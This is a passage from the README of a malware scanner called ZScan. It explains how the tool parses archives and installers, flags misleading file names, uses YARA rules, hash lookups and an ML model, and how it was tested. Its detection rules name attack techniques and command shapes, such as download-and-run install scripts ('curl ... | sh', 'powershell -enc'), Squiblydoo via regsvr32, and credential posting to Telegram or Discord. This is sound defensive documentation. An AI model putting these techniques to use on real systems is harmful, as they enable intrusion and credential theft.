way that GNU tar (Linux), libarchive (Windows' own `tar.exe` and File Explorer, macOS, BSD), 7-Zip, npm and
Python (and with it pip) go, and scans every file that one of them finds. Until version 0.51 it only read
such archives as Python does, which ends at the first odd header.

- **Contents of something that has none.** If the header of a link, a pipe or a device says that it has
  contents, GNU tar 1.35 passes over them when it lists the archive, but takes them for more files when it
  unpacks it (CVE-2026-5704, [Red Hat](https://bugzilla.redhat.com/show_bug.cgi?id=2455360)).
- **Two sizes.** A header in front of a file can give another size than the file's own header. A program that
  goes by the wrong one takes the files of an archive in the archive for some of the outer one (TARmageddon,
  CVE-2025-62518, [The Hacker News](https://thehackernews.com/2025/10/tarmageddon-flaw-in-async-tar-rust.html)).
- **npm's rules.** npm unpacks packages with a reader of its own. It refuses headers that all other programs
  take, and looks for the next one right behind them. Up to version 7.5.15 it also took the size of a file for
  that of the header in front of it (CVE-2026-53655,
  [advisory](https://cve.circl.lu/vuln/ghsa-vmf3-w455-68vh)). ZScan knows the rules of three versions.
- **Python's rules.** If several headers say more about a file, the first of them counts for Python, and the
  last one for others. Until 2026 it took a file for a folder, and its contents for more files, if the wrong
  one of its names ended with a slash (CVE-2025-13462,
  [announcement](https://mail.python.org/archives/list/security-announce@python.org/thread/EOMI5I66ZMKQ2INNFT6T7IAIKUGPZYIE/)),
  and until 2025 a size less than zero led it back to an earlier place (CVE-2025-8194). ZScan knows the
  rules of three versions here, too.
- **Files with holes.** Long rows of zeros in a file can be left out, with a map that says where the rest
  belongs. There are five ways to write such a map, of which 7-Zip knows one, libarchive four and GNU tar all.
  So a program that is stored back to front is a program for one of them, and junk for another. ZScan reads
  these files with and without their map.
- **Archives in odd places.** 7-Zip opens a tar archive that stands behind up to 8 MiB of anything else, under
  any name but `.tar`. GNU tar and libarchive go on behind damaged headers. And no list shows what stands
  behind the end of the archive. ZScan reads all of that.

| | |
|---|---|
| Programs find different files, or put a file together differently | HIGH |
| A program or another archive behind the end | MED (INFO behind other data, as in a disk image) |
| A file of another kind that is a tar archive as well | MED (INFO for a text, if the usual mark of an archive is missing) |
| Damaged headers, kinds of files that don't exist, more files behind the end, something in front | INFO |

These flaws are known from researchers, or turned up when ZScan was compared with the programs on random
archives. No report of an attack that uses them was found.

### Links in archives

An archive can hold links: names that stand for another place on the computer. If `x` is a link to the
Startup folder, and a file called `x/a.exe` follows, a program that isn't careful writes that file to the
Startup folder. Programs should refuse this, but there was a way around the check of many:

- UnRAR on Linux (CVE-2022-30333, [Rapid7](https://www.rapid7.com/blog/post/ra-cve-2022-30333-analysis/)). It was
  used against mail servers, which unpack attachments by themselves
  ([SecurityWeek](https://www.securityweek.com/unrar-vulnerability-exploited-wild-likely-against-zimbra-servers/)).
- 7-Zip on Windows before version 25.00 (CVE-2025-11001,
  [Help Net Security](https://www.helpnetsecurity.com/2025/11/19/7-zip-vulnerability-is-being-actively-exploited-nhs-england-warns-cve-2025-11001/)).
- The readers of npm and pip ([CVE-2026-23745](https://scout.docker.com/vulnerabilities/id/CVE-2026-23745),
  [CVE-2026-24842](https://scout.docker.com/vulnerabilities/id/CVE-2026-24842),
  [CVE-2026-26960](https://scout.docker.com/vulnerabilities/id/CVE-2026-26960),
  [CVE-2025-8869](https://osv.dev/vulnerability/CVE-2025-8869)). In 2026 researchers looked at 85 projects in ten
  programming languages, and found 16 more flaws of this kind
  ([Liu et al.](https://www.usenix.org/system/files/usenixsecurity26-liu-yongheng.pdf)).

ZScan reads the links in tar, zip, 7-Zip, RAR and cpio archives, in Mac installer packages, and in disk images
that have some (Rock Ridge). Programs differ in which links they make, in when they make them, and in what
they take for the target of one. So ZScan takes every link that one of them makes, and finds every place that
a path can lead to, also through several links.

| | |
|---|---|
| A file or another link whose path goes through a link out of the folder, or that has the name of such a link | HIGH |
| A second name (a hard link) for a file out of the folder | HIGH |
| Links that lead to more places than can be followed | HIGH |
| A link to a place on another computer (`\\server\share`), which Windows connects to when it is opened | MED |

A link that leads out of the folder is no sign of an attack by itself: many packages for Linux have some. But
no honest archive has a file behind one, because the programs that make archives don't go through links.

Some entries are a link for one program and a file for another. 7-Zip makes a file of a link that has more in it
than a path can be long, for example, and WinRAR makes one of a link in an old RAR file that wasn't made on Unix.
ZScan takes these for both.

A link can also give a file another ending. What is only a text as `readme.txt` runs as a script if a link
called `setup.cmd` leads to it. So such a file is scanned under both names. If an archive has several files
called `readme.txt`, all of them are, as it depends on the program which one the link leads to.

### 7-Zip files

ZScan reads the structure of 7-Zip files itself, and reads it the way 7-Zip does. Until version 0.52
libarchive (see below) read them, which finds less in them than 7-Zip:

- **Files that are marked as something else.** An archive can say of a file that it is a folder, a pipe or a
  device. libarchive goes by that, but 7-Zip unpacks the file.
- **Lists that only 7-Zip can read.** 7-Zip passes over what it doesn't know in the list of files, finds
  names and other parts of it that are kept elsewhere in the archive, and looks for another start of an
  archive if the first one is wrong. libarchive gives up on the whole archive then.
- **Steps that only 7-Zip can undo.** A file can be packed in up to 32 steps, one after another. libarchive
  knows two at most.
- **Damaged files.** 7-Zip leaves on the disk what it has unpacked until it comes to the damage, and goes on
  with the next file. A program with a damaged end still runs. libarchive gives up to 64 KiB less, or nothing
  at all.

ZScan undoes the steps itself, mostly with Python's own decompressors. So 7-Zip files can be read on
Windows 10 as well, whose copy of libarchive doesn't know LZMA, 7-Zip's usual way to pack
([tested here](https://qiita.com/yokra9/items/b1b2e92e534f5d39990a), in Japanese). Only PPMd, and the
Zstandard of 7-Zip's offshoots such as NanaZip, need libarchive. Packed with Deflate64, with the RISC-V filter,
with some unusual settings of LZMA, with Deflate in an odd form that other programs refuse, or in the other ways
that only offshoots have, a file is reported as not scanned, and so is one with a password. Its name is still
checked, unless the names are encrypted, too.

A file in a solid archive can only be reached by unpacking everything in front of it. ZScan stops once
that would add up to more than 512 MiB (`Limits.max_work_bytes`), also in RAR files. No 7-Zip file can keep
the reader busy for long, while a damaged one could do that without end until version 0.52.

### Cpio archives

Cpio archives hold the files of Mac installer packages (see above), and those that Linux starts with. macOS,
7-Zip and Windows' own `tar.exe` unpack them as well. There are five kinds. ZScan reads all of them, and goes the
ways of libarchive (see below), 7-Zip and GNU cpio, which find different files in an odd archive:

- **Something between the files.** 7-Zip stops there. The other two look for the next file, each in its own way,
  and each of them misses some.
- **Contents of something that has none.** GNU cpio takes what is in a folder, a pipe or a device for more files.
- **An end that is none.** An archive ends with an entry called `TRAILER!!!`. libarchive goes on if there is more in
  that name, behind a zero byte.
- **Files that share their contents.** If a file has several names in an archive, all of them have the same number,
  and it is enough if one has the contents. 7-Zip gives those to every empty file with that number in front of it.
  libarchive writes them into one file if the entries say that it has several names, even what is in a folder. So an
  empty file called `run.cmd` can get what is in `notes.txt`. ZScan scans such contents under each of these names.
- **Kinds of files that don't exist.** 7-Zip and libarchive unpack them like any other file.

An archive with something between its files, a wrong end, or files that only GNU cpio finds gets an INFO line. All of
this turned up when ZScan was compared with the programs on random archives.

### Zstandard, cabinets and disk images

These are unpacked by libarchive, through a small built-in binding, and so is what is packed in RAR
files. Windows 10 and 11 have it built in (`System32\archiveint.dll`, which Windows' own `tar.exe` and File
Explorer use), Linux has it as the `libarchive13` package and macOS ships it. `ZSCAN_LIBARCHIVE` can point
at another copy. As with zip and tar, everything happens in memory: nothing is written to disk and no
program is started. For Zstandard, a copy of libarchive that was built without it would start a program
named `zstd`: the first one that it finds, on Windows also in the current folder, which may be the one that
is scanned. ZScan doesn't let it, and reports these files as not fully scanned.

- libarchive stops at a damaged member of a cabinet or disk image. ZScan reads what it gives of that one,
  and still checks the names of the others.
- Without libarchive these files are reported as not fully scanned.

### Self-extracting archives and installers

Many programs carry data after their last section. ZScan looks at the first MiB of it:

- **Self-extracting 7-Zip, RAR and zip archives** (7-Zip's and WinRAR's SFX modules, zip
  self-extractors, Python's script launchers) are unpacked like any archive of that kind, and the
  program gets an INFO finding saying so. Members show as `setup.exe!bin/tool.dll`. Suspicious text
  in the archive counts once, for the member, not again for the program.
- **Signed self-extractors.** When the archive comes before the program's signature, the signature
  covers it, so its members count as part of the program: on a validly signed one, ZScan's general
  warning signs in the members are listed but not counted, as for the program itself. An archive
  added after signing is not covered and counts in full.
- **PyInstaller programs** (Windows and Linux): Python programs frozen with PyInstaller carry the
  Python runtime, their scripts, their modules (zipped into a `PYZ` archive) and data files, each
  compressed. ZScan reads PyInstaller's table of contents and scans every bundled file, including each
  module in the PYZ (`app.exe!PYZ.pyz/app.payload.pyc`), so a malicious script inside is found even
  though the loader in front looks the same in every such program. The PYZ index is read by a small
  parser that only accepts plain values (Python's own `marshal` must not be fed hostile data), and
  files encrypted with PyInstaller's old `--key` option are reported as not fully scanned. The
  compressed bundle no longer counts as "very high file entropy" for the program, since its files
  are checked one by one; the same goes for self-extracting archives.
- **Compiled HTML Help (`.chm`)**: help files open in a viewer that runs their scripts and ActiveX
  with full rights, an old mail-delivery trick that is still used. ZScan reads the CHM directory and
  scans the files stored uncompressed; files in the LZX-compressed section are listed by name only,
  so the help file is reported as not fully scanned. A help file that carries programs or scripts
  (`.exe`, `.dll`, `.ps1`, `.vbs`, `.js`, `.hta`, `.bat`, `.lnk` ...) is HIGH.
- **Shell files that reach another computer** (`.url`, `.scf`, `desktop.ini`, `.library-ms`,
  `.searchConnector-ms`): small text files Explorer acts on by itself, mailed because they carry no
  program. An Internet shortcut whose URL is a file on another computer (`file://server/share/x.exe`,
  the SmartScreen bypass CVE-2024-21412) or a handler scheme such as `search-ms:` is HIGH, and so is a
  library or search connector that shows a remote share or WebDAV folder. An icon path on another
  computer (`IconFile=\\server\x.ico`) is MED: Explorer connects there as soon as the folder is
  shown and sends the Windows sign-in hash. So is a Windows theme (`.theme`, also inside a
  `.themepack`) whose wallpaper or other path is on another computer (CVE-2024-21320), and a
  ClickOnce shortcut (`.appref-ms`) or deployment manifest (`.application`), which downloads an
  app from a web server and starts it (the detail says when the manifest is not signed). Web
  links and paths on this computer are left alone.
- **Management Console files (`.msc`)**: an XML console that mmc.exe opens with administrator
  tools at hand, mailed (often as `Report.pdf.msc`) because one double-click runs code. A string
  that uses the `res://apds.dll/redirect.html` script flaw (GrimResource) or a `javascript:` /
  `vbscript:` link is HIGH; a taskpad task that starts PowerShell, cmd or another interpreter is MED,
  and HIGH with a risky command line. Other console files are noted as INFO.
- **Code packages that run something when installed** (npm `package.json`, Python `setup.py` and
  `.pth` start-up files): malicious packages carry a line, not a program. An npm
  preinstall/install/postinstall script that downloads and runs code (`curl ... | sh`,
  `iwr ... | iex`, `powershell -enc`, `base64 -d | sh`) is HIGH; one that only downloads, or runs
  inline `node -e` code that evals or starts processes, is MED. A setup.py or .pth file that
  `exec`s decoded data (base64, zlib, marshal, hex), or downloads and then runs something, is HIGH;
  a .pth start-up line that starts processes or connects out is MED. Checked on every
  package.json, setup.py and .pth file on a development machine (1,059 files): none flagged.
- **Registry files (`.reg`)**: one double-click (and one prompt) writes every value in them.
  ZScan parses them as text (REGEDIT4 or 5.00, ANSI or UTF-16, `hex(2):` values decoded) and
  reports auto-start values (Run keys, Winlogon Shell/Userinit, Image File Execution Options
  Debugger, AppInit_DLLs, Command Processor AutoRun, Active Setup, service ImagePath, the
  ms-settings open command used to bypass UAC) as MED, HIGH when the command has a first-stage
  shape; turning Windows Defender off is HIGH; Defender exclusions and turning UAC off are MED. In
  a large export (a hive backup, over 100 keys) ordinary auto-start entries are only INFO.
- **Script components and AutoRun** (`.sct`, `.wsc`, `autorun.inf`): `regsvr32 /i:URL scrobj.dll`
  runs a scriptlet's registration script through a signed Windows program ("Squiblydoo"). A
  scriptlet is LOW and its script blocks are scanned as members (`update.sct!script-1.js`); one
  whose script starts programs or downloads (WScript.Shell Run, XMLHTTP, ADODB.Stream, PowerShell)
  is HIGH. An `autorun.inf` that offers a program in AutoPlay (discs and disk images) is LOW, and
  HIGH when it starts a script or an interpreter with a risky command line.
- **Excel add-ins and WMI subscriptions** (`.xll`, `.mof`): an XLL is a DLL that Excel loads and
  calls (`xlAutoOpen`) when the file is opened, so a mailed one runs code with one double-click; a
  DLL exporting Excel's add-in entry points is MED. A MOF file that binds a WMI event filter to a
  command-line or script consumer sets up a permanent subscription that runs as SYSTEM whenever
  the event fires, a favourite of fileless malware: HIGH, or MED when the binding is not in the
  same file. A script consumer's script is scanned as a member (`x.mof!wmi-consumer-1.vbs`).
- **HTML smuggling**: a web page or SVG image with script can carry a program, zip or disk image as
  a long base64 string and save it from inside the browser, so mail filters and proxies only ever
  see a web page. ZScan decodes base64 blobs (2 KiB and up, also when split into `"..." + "..."`
  pieces) in pages with script, and any that turns out to be a program, archive, disk image, Office,
  OneNote, shortcut or PDF file is scanned as a member (`invoice.html!smuggled-1.zip!Invoice.pdf.com`).
  A page that both carries one and saves it (`createObjectURL`, `a.download`, `msSaveOrOpenBlob`)
  is HIGH; one that only carries it is LOW. Images, fonts and other web assets are left alone.
- **Obfuscated scripts**: JavaScript, VBScript and PowerShell droppers hide their text. Heavy use of
  one trick is MED: 20 or more `_0x1a2b`-style names (javascript-obfuscator), `fromCharCode` used
  throughout a small script that also evals, 50+ `Chr()` calls, 30+ PowerShell `[char]` casts,
  keywords broken up with backticks (``I`E`X``), or strings reassembled from `"{2}{0}{1}" -f` pieces.
  A script counts as obfuscated once, however many tricks it uses. Big minified libraries
  (TypeScript, pdf.js) stay quiet.
- **Phishing pages sent as attachments**: an `.html`/`.svg` file that asks for a password and sends
  it to another site (a form posting to a full `https://` address, or `fetch`/`XMLHttpRequest`/
  `$.post` to one) is MED; sending it to Telegram's bot API, a Discord webhook or a form-collector
  service is HIGH. The detail names the brand the page imitates when it says so (Microsoft,
  DocuSign, DHL ...). Saved copies of real sign-in pages post to their own relative address and stay quiet.
- **Windows Installer packages** (`.msi`, `.msp`, `.mst`): every stream that isn't a database table
  is scanned: the cabinets with the files to install (unpacked, `setup.msi!product.cab!app.exe`) and
  the Binary and Icon streams, where custom actions keep the DLLs, programs and VBScript or JScript
  they run during installation. Stream names are decoded from MSI's compact encoding. The
  CustomAction table is read too: inline JScript and VBScript actions are scanned as scripts
  (`setup.msi!CustomAction/Name.vbs`, plus a LOW note), and an action that starts PowerShell, cmd,
  mshta and the like with a risky command line (download, hidden window, encoded command) is HIGH.
  Other tables aren't interpreted, but their text gets the usual string checks.
- **NSIS installers** (Nullsoft, behind many free tools' `setup.exe`): ZScan reads the installer's
  data block in memory (zlib or LZMA, solid or not, ANSI or Unicode), takes each file's name and
  destination from the install script (`setup.exe!$INSTDIR\bin\tool.dll`) and scans every file it
  carries, plus the blocks no instruction names (uninstaller, icons). Nothing is run and the script
  is not otherwise interpreted. An installer that puts files in the Startup folder (`$SMSTARTUP`) is
  MED: installers make Start-menu shortcuts, not start-up entries. NSIS's own bzip2 variant is not
  read; those installers are listed as not fully scanned.
- **Installers ZScan can't unpack yet**, such as Inno Setup, are reported as not fully scanned, and
  so is any other appended data of 1 MiB or more that is densely packed (compressed or encrypted),
  since what a program unpacks from it was not checked.

Old drivers mark the section of their start-up code (`INIT`, which Windows discards once the driver
has started) writable as well as executable. In a driver that is listed as INFO rather than as a
sign of packing.

### Misleading file names

People judge a file by its name, and Windows leaves out the endings it knows: `Invoice.pdf.exe` shows
as `Invoice.pdf`. ZScan flags names that say something else than what the file is, on disk, in every
kind of archive, in mail and in documents:

| Trick | On disk | In an archive |
|---|---|---|
| The real ending is pushed out of sight by blanks or underscores: `Invoice.pdf________.exe`. In 2024, 26 blanks of the braille alphabet kept Windows' own warning from showing that `Books_A0UJKO.pdf` ended in `.hta` (CVE-2024-43461, [BleepingComputer](https://www.bleepingcomputer.com/news/security/windows-vulnerability-abused-braille-spaces-in-zero-day-attacks/)) | HIGH | HIGH |
| A character that turns the reading direction, so that `invoice[RLO]fdp.exe` shows as `invoiceexe.pdf` ([MITRE T1036.002](https://attack.mitre.org/techniques/T1036/002)); MED if the real ending is harmless | HIGH | HIGH |
| A second ending that runs: `beach.jpg.exe` ([MITRE T1036.007](https://attack.mitre.org/techniques/T1036/007/)) | MED | MED |
| A shortcut called like a document: `Invoice.pdf.lnk`. Windows never shows the ending of a shortcut | MED if it starts a program that isn't an installed one | MED (`.url` and the like too) |
| A program, or a script that says so in its first line, called like a document, a picture, sound or a text: `photo.jpg` | MED | MED |
| A decoy with a program behind a space, `Invoice.pdf .cmd` (WinRAR CVE-2023-38831) | HIGH | HIGH |
| A way out of the folder the archive unpacks to (`../`, `C:\`, `\\server\`), known as "zip slip". WinRAR's ACE bug (CVE-2018-20250) used it to drop programs into the Startup folder | | HIGH |
| An absolute path such as `/etc/cron.d/job` | | MED |
| A program in an NTFS stream of another file: `readme.txt:update.exe`, or any program in one of the streams that RAR files can hold | | MED |
| A stream in a RAR file whose name leads out of the folder (WinRAR CVE-2025-8088) | | CRIT |
| A `.bat`, `.cmd` or `.hta` file that is another kind of file as well, such as a cabinet or a picture. Windows runs it all the same, and other scanners take it for what it starts with. The malware ModiLoader came that way in December 2024 ([AhnLab](https://asec.ahnlab.com/en/85834/)); one that unpacks the cabinet from itself, as that did, is HIGH | MED | MED |

In an archive each trick counts once, however many members use it, and names are checked even for
members that could not be unpacked, such as password-protected ones. On disk, a valid Windows signature
excuses a second ending and an odd name for a program, but not an ending that is out of sight.

Software has odd names too, so some are left alone: programs named in dotted words (GRASS GIS's
`r.out.png.exe`, .NET's `Contoso.Reports.Pdf.exe`), scripts deep in larger archives that are named after
what they make or test (`test.pdf.js`), the shortcuts Windows makes itself (its list of recent documents
holds an `Invoice.pdf.lnk`, but that one opens `Invoice.pdf`), and on disk a `.js` file that doesn't use
Windows' script host.

### Community rules (`--update`)

Downloads YARA-Forge's latest release (`--rule-pack core|extended|full`, default `core`), checks it
compiles, and stores it precompiled in the cache folder (`~/.cache/zscan`, or `$ZSCAN_HOME`). If a
download is broken, the previous rules stay in place. YARA-Forge `score` maps to severity:
85+ CRIT, 70+ HIGH, 60+ MED, lower LOW. Two kinds of rule are capped at MED, because on a Windows PC
they fired on validly signed software: the Malpedia rules generated by yara-signator (names ending
in `_Auto`, about a third of `core`), which match code sequences that also occur in shared libraries
such as OpenSSL or a compiler runtime, and threat-hunting rules (`Hunting` in the name). Use
`--no-community` to scan without them. The rules
come from many authors under their own licenses, so they are downloaded, not stored in this repo.

`--update` also saves MalwareBazaar's recent SHA-256 list (last 48 hours, CC0) as an offline hash
list that is checked on every scan. abuse.ch now requires a free Auth-Key for it, so this step runs
only when `MALWAREBAZAAR_API_KEY` is set (the same key `--intel` uses), and is skipped with a note
otherwise. The keyed download is written from abuse.ch's documentation and has not yet been tried
against the live service.

### Online hash lookups (`--intel`)

Off by default, because it sends file hashes to third parties.

| Source | Needs | Result |
|---|---|---|
| CIRCL hashlookup | nothing | INFO "known-good file" if the hash is in NSRL or similar |
| MalwareBazaar | `MALWAREBAZAAR_API_KEY` (free abuse.ch Auth-Key) | CRIT if the hash is a known sample |
| VirusTotal | `VT_API_KEY` | CRIT at 5+ engines, MED at 1 to 4 |

VirusTotal's free tier allows 4 requests a minute, so zscan waits 15 s between calls
(`VT_MIN_INTERVAL` to change it) and only asks about executables, scripts, Office/PDF files,
archives and anything already flagged. Answers are cached for 24 hours. A network failure is a
warning, not a crash.

### ML check (`--ml`, optional)

Rules and signatures only catch what someone has already seen. `--ml` adds a second opinion for
**ELF** (Linux programs), **PDF** and **APK** (Android apps) files: a model reads 696 numbers about
the file (how often each byte value occurs, how random each stretch looks, counts of telltale text
such as `/bin/`, `http://` or `password`) and answers how much the file resembles malware rather than
benign programs, from 0 to 1. Windows programs (PE) are not covered yet.

```bash
pip install -e '.[ml]'     # numpy and lightgbm
zscan --update-ml          # downloads 3 models, about 11 MB, from huggingface.co into the cache folder
zscan --ml -v suspicious.elf
```

```
SUSPICIOUS score= 15  suspicious.elf
    type=elf size=912344 entropy=7.1 sha256=...
    [MED ] ML model: resembles known malware  (score 0.997, EMBER2024 ELF model)
```

(illustration of the format, not real output)

- **Models and data.** The classifiers published with the [EMBER2024](https://github.com/FutureComputing4AI/EMBER2024)
  dataset (3.2 million files, Apache-2.0, KDD 2025). zscan trains nothing and stores no malware: the
  dataset holds numbers computed from files, not the files. zscan recomputes those numbers itself
  (`zscan/ml/features.py`); see `THIRD_PARTY_NOTICES.md`.
- **Reading the result.** A score from 0.99 up (change with `--ml-threshold`) is reported as MED, so
  the file counts as suspicious; from 0.90 as a weak LOW hint. With `-v` every scored file shows its
  score, and `--json` has an `ml` entry with the model name and score. The check can never make a file
  *malicious* alone: it is a statistical guess about files nobody has seen, so it only adds to what
  YARA and the heuristics found. A missing model, or a file too small to judge, is listed under "not
  fully scanned" instead of passing silently.
- **Downloads.** `--update-ml` fetches over HTTPS from huggingface.co. A model is installed only after
  LightGBM can load it and it has the expected 2,568 columns, and its SHA-256 is saved next to it. The
  expected checksums are not pinned inside zscan yet; that needs one verified download first.
- **Cost.** Reading each file's text and byte patterns is the slow part. A scan of 3,353 system files
  (1,794 of them ELF programs, 1.5 GB) with `-j 4` took 56 s with `--ml` instead of 35 s, about 50 ms
  per program. That was timed with a stand-in model, so the model call itself (one LightGBM
  prediction per file) is the one part not measured with the real models.
- **Measuring it yourself.** `python -m zscan.ml.evaluate fetch DIR` downloads EMBER2024's test and
  challenge data; `... test --kind elf --data DIR/ELF_test.zip --challenge DIR/challenge.zip` reports how
  much newer malware is caught at what false-alarm rate (the test set is the 12 weeks after the
  training weeks); `... local --kind elf /usr/bin /opt` scores your own programs to show how many
  false alarms to expect on your machine. Pick `--ml-threshold` from that.

**What has and has not been checked.** The feature numbers are identical to the official extractor's
on 1,026 real files from the build machine (446 ELF programs and 580 other files: source code, text,
archives, images, documents). Every value of all four groups was compared with a verbatim copy of the
official code; `python -m zscan.ml.verify` repeats that check against an installed copy of the
official package. The download, loading, scoring, command-line and parallel paths are covered by
tests that use a small stand-in model. What is **not** measured yet is how well the real models work
through zscan: the machine this was built on could not reach Hugging Face, so the real models and
test data were never downloaded. Until `evaluate test` and `evaluate local` have been run, treat the
default threshold of 0.99 as a provisional guess, and expect that programs unlike the training files
(distribution packages, custom builds) may score high without being malicious.

## Tests

```bash
pip install -e '.[test,ml]' && pytest   # without the ml extra, the ML tests are skipped
```

Decryption is tested both ways, in plain Python and with the `cryptography` package: the ciphers
against the standard test vectors (FIPS-197 and NIST SP 800-38A for AES, RFC 6229 for RC4,
`tests/test_ciphers.py`), PDFs and zip archives on files the tests encrypt themselves, and on files
real tools made, as a check that doesn't share ZScan's mistakes: six tiny documents encrypted by
qpdf (a one-line script and a fake attachment, `tests/qpdf_samples.py`), eight small zips
locked by 7-Zip, Info-ZIP and bsdtar (`tests/zip_samples.py`), and six Office files encrypted by
LibreOffice and msoffcrypto-tool (`tests/office_samples.py`). Embedded objects are tested on documents
LibreOffice wrote with a packaged file and an equation, and on the MTEF data of twelve equations it
saved (`tests/object_samples.py`). Office files the tests encrypt
themselves were checked the other way round: LibreOffice and msoffcrypto-tool open them. Tar files are read by
Python's own reader as well, whatever its version: all that it unpacks from 600 random archives must be among
what ZScan reads.

CI runs the suite on Linux with Python 3.10 to 3.13, and on Windows with Python 3.12. Tests build harmless samples at runtime (the EICAR test
string, hand-made non-runnable PE, ELF and Mach-O files, Mac installer packages and launch items, saved
email (messages, mailboxes, Outlook items and `winmail.dat`), PDFs (encrypted ones too), password-protected zips, encrypted Office documents, documents with packaged files, exploit-shaped (but inert) Equation Editor data, links of every kind, Word fields and Excel formulas that would start the calculator or Notepad, scripts with ransomware-style commands, nested, damaged and booby-trapped archives). Network sources are faked, so tests run offline. No real malware is used
or stored. A fuzz test feeds each file kind 150 randomly damaged copies to check that nothing
crashes or hangs.

Before a release, run `python tools/own_history.py` as the last step before committing (with the
community rules installed). It rewrites `zscan/own-history.sha256` from the git history and the
working tree, so the new version recognises copies of every earlier one. A checkout where the
tests have run also holds compiled tests in `tests/__pycache__`; ZScan flags those, since they
carry the test samples, and they are never shipped.

## How well does it hold up?

Checked on a stock Linux box (nothing on it is malware), with the YARA-Forge core rules loaded:

| Test set | Result |
|---|---|
| Whole machine: 166,487 files under `/usr`, `/opt`, `/etc`, `/var` and more, including archives | 0 malicious. 9 suspicious: 8 Go toolchain test fixtures that really are unrunnable ELF files (entry point outside any executable segment), and 1 Google Cloud SDK install script that really does download and run an installer with PowerShell |
| Same scan before the string checks were tuned (144,614 files) | 59 suspicious, mostly documentation, UI strings and install instructions that mention `downloadFile` or `curl ... \| bash` |
| System folders (`/usr/bin`, Python packages, shared libraries) | 6,260 files, 0 flagged, 43 s with `-j 4` |
| Compressed files | 1,658 `.gz`, `.xz`, `.bz2` and `.zst` files, 0 flagged |
| ELF reader against `readelf` | Sections, segment flags and imports agree on 1,500 real binaries |
| Mach-O reader against LLVM's `llvm-nm` and `llvm-otool` | Imports and libraries agree on all 162 parts of 142 real Mac binaries (Node.js, CMake, uv, ruff, Go programs, and the compiled parts of NumPy, OpenCV, Pillow, gRPC, ONNX Runtime and other Python packages); the 110,171 signed pages all match their signatures |
| Those packages scanned whole (6,867 files) | 0 flagged. One LOW: a library in a Python package that still searches its build folder `/tmp/zmq/lib` |
| Saved email: 32 real messages from the mail-parser project's tests (newsletters, bounces, deliberately malformed mail, spam, an Outlook `.msg`) | 4 are phishing mails that carry malware (a `.js` in a zip in a zip, twice; an `.exe` in a zip, twice): all 4 suspicious, the other 28 clean. ZScan 0.37 found all 32 clean |
| Recognising saved mail by its content, on the whole machine (199,751 files, none of them mail) | None taken for mail |
| `winmail.dat` reader against the tnefparse project's 19 test files | Same attachment names on all 18 it lists (the 19th only holds an attached distribution list), every compressed RTF body unpacks to its stated size with a matching checksum, and all 19 scan clean |
| PDF files: 139 test documents from the pypdf, pikepdf and pdfx projects (damaged and encrypted files, forms, attachments, a US government form full of JavaScript) | All clean. 3 LOW for scripts that run by themselves, which those documents really have |
| PDF files: all 3,407 manuals in TeX Live's `texlive-latex-extra-doc` (775 MB, some with JavaScript, video, Flash and 3D) | All clean, in 33 s of processor time for the lot; the slowest file (13 MB) takes under a second. LOW only for what is really there: 14 documents whose scripts run by themselves (AcroTeX exercise sheets), 4 with Flash or video, and the high entropy of the compressed 3D model one carries. The 15 video, Flash, sound and picture files they carry are recognised as such |
| PDF decryption: 324 of those PDFs encrypted by qpdf in 6 ways (RC4 with 40 and 128 bits, also with crypt filters; AES with 128 bits; AES with 256 bits, with and without encrypted metadata) | The same scripts, attached files and findings as the unencrypted copies in all 1,944 documents, in plain Python and with the `cryptography` package. In plain Python, AES-256 adds about 0.2 s per document (its password check is slow on purpose), the others a few milliseconds |
| The 3,546 PDFs above, against ZScan 0.41 | Only the 3 encrypted ones it couldn't read before changed: the government form now opens (one LOW more, for its scripts that run when it opens; its XFA form parts are no longer listed as unreadable attachments), and the 2 that need a password are reported as before. No slower |
| Password-protected zips: 8 small ones locked by 7-Zip 23.01, Info-ZIP Zip 3.0 and bsdtar 3.7.2 (the classic method, and AES with 128, 192 and 256 bits, AE-1 and AE-2; ASCII and non-ASCII passwords), and 5 of 3 to 4 MB | All open with the right password and none with a wrong one, in plain Python and with the `cryptography` package; the 3 MB ones in 0.3 to 1.4 s. 7-Zip accepts all 48 kinds of zip the tests encrypt themselves (each method with each compression, with and without a data descriptor), and bsdtar the 32 without bzip2, which it can't unpack when encrypted |
| Zip structure: one Word document in 41 forms, 40 of them odd or damaged (a missing directory, wrong sizes, impossible version numbers, two archives joined and so on), each read by other programs too | ZScan reads the text of all 41 (0.47: 12). 7-Zip 23.01 reads 27, unzip 6.0 25, bsdtar 3.7.2 23, Java 21 22, LibreOffice 24.2 8. With a DDE command that starts a program in the document, ZScan reports all 41 as malicious (0.47: 8) |
| 771 real zip archives on the machine (Java, Python, Go and others) against Python's `zipfile` | The same files with the same contents in all. Only Go's own deliberately broken test archives are called odd |
| 88 real RAR files from the tests of libarchive, rarfile and patool (39 in the format of RAR 1.5 to 4, 49 in that of RAR 5) against UnRAR 7.00 | Of the 118 files that UnRAR unpacks from them, ZScan reads 114 the same (0.50: 109) and says what is wrong with the other four: two are packed by RAR 1.5, one is larger than 64 MiB, and one libarchive unpacks wrongly |
| RAR files put together at random from every kind of block, with odd fields, nested in each other, and with up to four lists that differ: 50,016 archives against UnRAR 7.00 | ZScan names every file that UnRAR lists. Of the 112,638 files that UnRAR unpacks, listed or not, it reads 98% the same. The report says of the others why they aren't read (locked, continued in another part, packed in an unknown way). In 5,060 archives UnRAR lists files that their headers don't have, and ZScan reports each of them |
| 20,638 RAR files with random damage against UnRAR 7.00 | Of the 25,673 files that UnRAR gets out of them, ZScan reads 93% the same and more of another 1%. The report says of the rest that they are damaged |
| 25,616 random solid RAR 5 files, some of whose files are broken, locked or of a wrong size, against UnRAR 7.00 | Of the 64,174 files that UnRAR unpacks, ZScan doesn't read 167. The report names them |
| RAR files built to keep the reader busy (51 kinds, up to 64 MB) | At most 4.9 s each, most under 2 s |
| Tar files put together at random from every kind of entry, with odd headers, sizes, long names and maps of holes: 24,321 archives, unpacked by 14 programs or versions: GNU tar 1.35 (with and without the security fixes of 2026), bsdtar 3.7.2, 3.7.7 and 3.8.9, 7-Zip 23.01 and 26.02, npm's reader (6.2.1, 7.5.15, 7.5.22) and Python's (that of 2024, 3.10.20, 3.12.3 and 3.13.18) | ZScan reads each of the 511,762 files that one of them unpacks, with the same contents, but for 109 archives, in which one of them puts a file with holes together in a way of its own. All of these are reported (HIGH) |
| 2,206 real packages with 264,806 files (source code from Ubuntu 14.04 and 24.04, packages from npm, PyPI, RubyGems and crates.io) | The same files as Python's reader finds, and nothing reported. One INFO: behind the end of one stands what was left in the buffer of the program that made it |
